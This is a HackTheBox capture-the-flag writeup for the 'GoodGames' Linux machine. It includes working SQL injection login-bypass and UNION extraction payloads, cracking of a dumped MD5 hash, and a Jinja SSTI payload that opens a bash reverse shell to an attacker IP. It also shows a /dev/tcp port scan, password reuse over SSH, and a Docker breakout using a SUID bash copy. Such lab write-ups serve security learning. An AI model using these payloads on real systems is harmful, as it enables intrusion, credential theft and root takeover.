---
title: "GoodGames HackTheBox Writeup: SQL Injection, SSTI and Password Reuse"
description: >-
  GoodGames HackTheBox Easy Linux machine writeup covering Exploiting
  Union-Based SQL Injections, Hash Cracking Weak Algorithms, Password Reuse,
  Exploiting SSTI, with practical enumeration, exploitation
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - goodgames
  - exploiting-union-based-sql-injections
  - hash-cracking-weak-algorithms
  - password-reuse
  - exploiting-ssti
  - basics-of-docker-breakouts
  - penetration-testing
  - privilege-escalation
---

# GoodGames

{% embed url="https://www.google.com/url?q=https://app.hackthebox.com/machines/446&sa=D&source=calendar&usd=2&usg=AOvVaw2ko0ihHJ569fSXeaF46YAQ" %}

{% hint style="warning" %}
**Skills:**

* Exploiting Union-Based SQL Injections
* Hash Cracking Weak Algorithms
* Password Reuse
* Exploiting SSTI
* Basics of Docker Breakouts
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1304).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1305).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.130 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1306).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (80)

<figure><img src="../../../.gitbook/assets/image (1307).png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80 10.10.11.130 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1309).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (1310).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1311).png" alt=""><figcaption></figcaption></figure>

**Directory search:**

We use Gobuster to search directories on the site:

```bash
gobuster dir -u http://GoodGames.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 --exclude-length 9265
```

We find a signup directory.

<figure><img src="../../../.gitbook/assets/image (1313).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1312).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Sql Injection:

Using **Burp Suite**, we can intercept the request allowing us to test SQL injection.

<figure><img src="../../../.gitbook/assets/image (1316).png" alt=""><figcaption></figcaption></figure>

### Basic SQL Injection:

To bypass authentication with a simple injection, we use:

```bash
admin ' or 1=1-- -
```

<figure><img src="../../../.gitbook/assets/image (1317).png" alt=""><figcaption></figcaption></figure>

This type of injection forces the condition to always be true (`1=1`), allowing access to the admin panel bypassing credential checks.

<figure><img src="../../../.gitbook/assets/image (1318).png" alt=""><figcaption></figcaption></figure>

### UNION-based injection

With a **Union-Based SQL** injection, we try to determine the number of columns to structure the queries in a way compatible with the database. Example:

```bash
admin' union select 1,2,3,4-- -
```

The server returns a response indicating a "login successful," showing that there are 4 columns.

<figure><img src="../../../.gitbook/assets/image (1323).png" alt=""><figcaption></figcaption></figure>

#### List Databases

To list the name of the current database, we use:

```bash
admin' union select 1,2,3,database()-- -&password=admin
```

<figure><img src="../../../.gitbook/assets/image (1325).png" alt=""><figcaption></figcaption></figure>

Then, to get all available databases:

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(schema_name) from information_schema.schemata-- -&password=admin
```
{% endcode %}

Result: `information_schema`, `main`

<figure><img src="../../../.gitbook/assets/image (1326).png" alt=""><figcaption></figcaption></figure>

#### List Tables

After identifying the `main` database, we list the tables in this database to explore the stored structures:

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(table_name) from information_schema.tables where table_schema='main'-- -
```
{% endcode %}

Tables found: `blog`, `blog_comments`, `users`.

<figure><img src="../../../.gitbook/assets/image (1327).png" alt=""><figcaption></figcaption></figure>

List the Columns of a Table

For the `users` table, we list the available columns:

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(column_name) from information_schema.columns where table_schema='main' and table_name='user' -- -
```
{% endcode %}

Columns found: `email`, `id`, `name`, `password`.

<figure><img src="../../../.gitbook/assets/image (1328).png" alt=""><figcaption></figcaption></figure>

#### Extraction of User Data

We then extract the data from the `users` table:

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(name,':',email,':',password) from main.user -- -
```
{% endcode %}

USER: `Admin`

EMAIL: `admin@goodgames.htb`

PASSWORD (hash): `2b22337f218b2d82dfc3b6f77e7cb8ec`

<figure><img src="../../../.gitbook/assets/image (1329).png" alt=""><figcaption></figcaption></figure>

### Password Decryption

You can use **CrackStation** to decrypt the MD5 hash obtained and recover the password in clear text.

{% embed url="https://crackstation.net/" %}

<figure><img src="../../../.gitbook/assets/image (1330).png" alt=""><figcaption></figcaption></figure>

## Vulnerability SSTI:

### Access to a Subdomain

To access a discovered admin subdomain, add it to the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (1319).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1320).png" alt=""><figcaption></figcaption></figure>

Finally, with the **admin** credentials, you can authenticate on this subdomain.

`admin:superadministrator`

<figure><img src="../../../.gitbook/assets/image (1331).png" alt=""><figcaption></figcaption></figure>

In the subdomain you will find a **Settings** tab where you can edit the admin user information (full name, date of birth and phone).

<figure><img src="../../../.gitbook/assets/image (1294).png" alt=""><figcaption></figcaption></figure>

If in the "full name" form you attempt to execute an SSTI attack, the server is vulnerable. To test this with `{{ }}`, let's try to see if it interprets the calculation:

```python
{{1+1}}
```

<figure><img src="../../../.gitbook/assets/image (1295).png" alt=""><figcaption></figcaption></figure>

Next, we'll run commands (for example, `id`):

```python
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

We discover that he is in the `root` group.

<figure><img src="../../../.gitbook/assets/{618B071D-718C-41A7-A0D3-215BFB9B750B}.png" alt=""><figcaption></figcaption></figure>

We will create a reverse shell to access the server

```python
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/10.10.14.5/443 0>&1"').read() }}
```

We listen to port 443 on our attack machine:

```bash
nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (1296).png" alt=""><figcaption></figcaption></figure>

### **Flag : user.txt** :)

<figure><img src="../../../.gitbook/assets/image (1297).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

Once you have access to the Linux server, here are the commands to perform for processing in the terminal:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

This will allow you to work much more efficiently and, above all, more comfortably.

### Docker Escape:

We observe that the IP address is not that of the machine (machine IP: 10.10.11.130; Docker container IP: 172.19.0.2).

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1298).png" alt=""><figcaption></figcaption></figure></div>

We will scan the ports manually, since `nmap` is not installed on the gateway (172.19.0.1):

```bash
for PORT in {0..1000}; do timeout 1 bash -c "</dev/tcp/172.19.0.1/$PORT
&>/dev/null" 2>/dev/null && echo "port $PORT is open"; done
```

We observe that port 22 is open (internally), so we can connect via SSH.

```bash
for PORT in {0..1000}; do timeout 1 bash -c "</dev/tcp/172.19.0.1/$PORT&>/dev/null" 2>/dev/null && echo "port $PORT is open"; done
```

<figure><img src="../../../.gitbook/assets/image (1299).png" alt=""><figcaption></figcaption></figure>

If we try to log in with the root account using the password `superadministrator` we cannot log in, but with `augustus` we manage to get a shell.

<figure><img src="../../../.gitbook/assets/image (1300).png" alt=""><figcaption></figcaption></figure>

### Bash SUID from Docker

Since in the Docker container, we are root, we will copy the bash binary from the normal host of the machine into the home directory of `augustus`:

```
cp /bin/bash .
```

<figure><img src="../../../.gitbook/assets/image (1301).png" alt="" width="556"><figcaption></figcaption></figure>

From Docker root, we will authorize the root group for this bash file and SUID permissions so that it runs as root:

```bash
chown root:root bash
chmod 4777 bash
```

We return to the SSH and we see:

`-rwsrwxrwx 1 root root 1234376 Oct 28 11:35 bash`

<figure><img src="../../../.gitbook/assets/image (1302).png" alt=""><figcaption></figcaption></figure>

### **Root Flag Obtained :)**

`./bash -p`

<figure><img src="../../../.gitbook/assets/image (1303).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{0BBA635D-1E6A-429D-9945-FBBFA6784D00}.png" alt="" width="528"><figcaption></figcaption></figure>
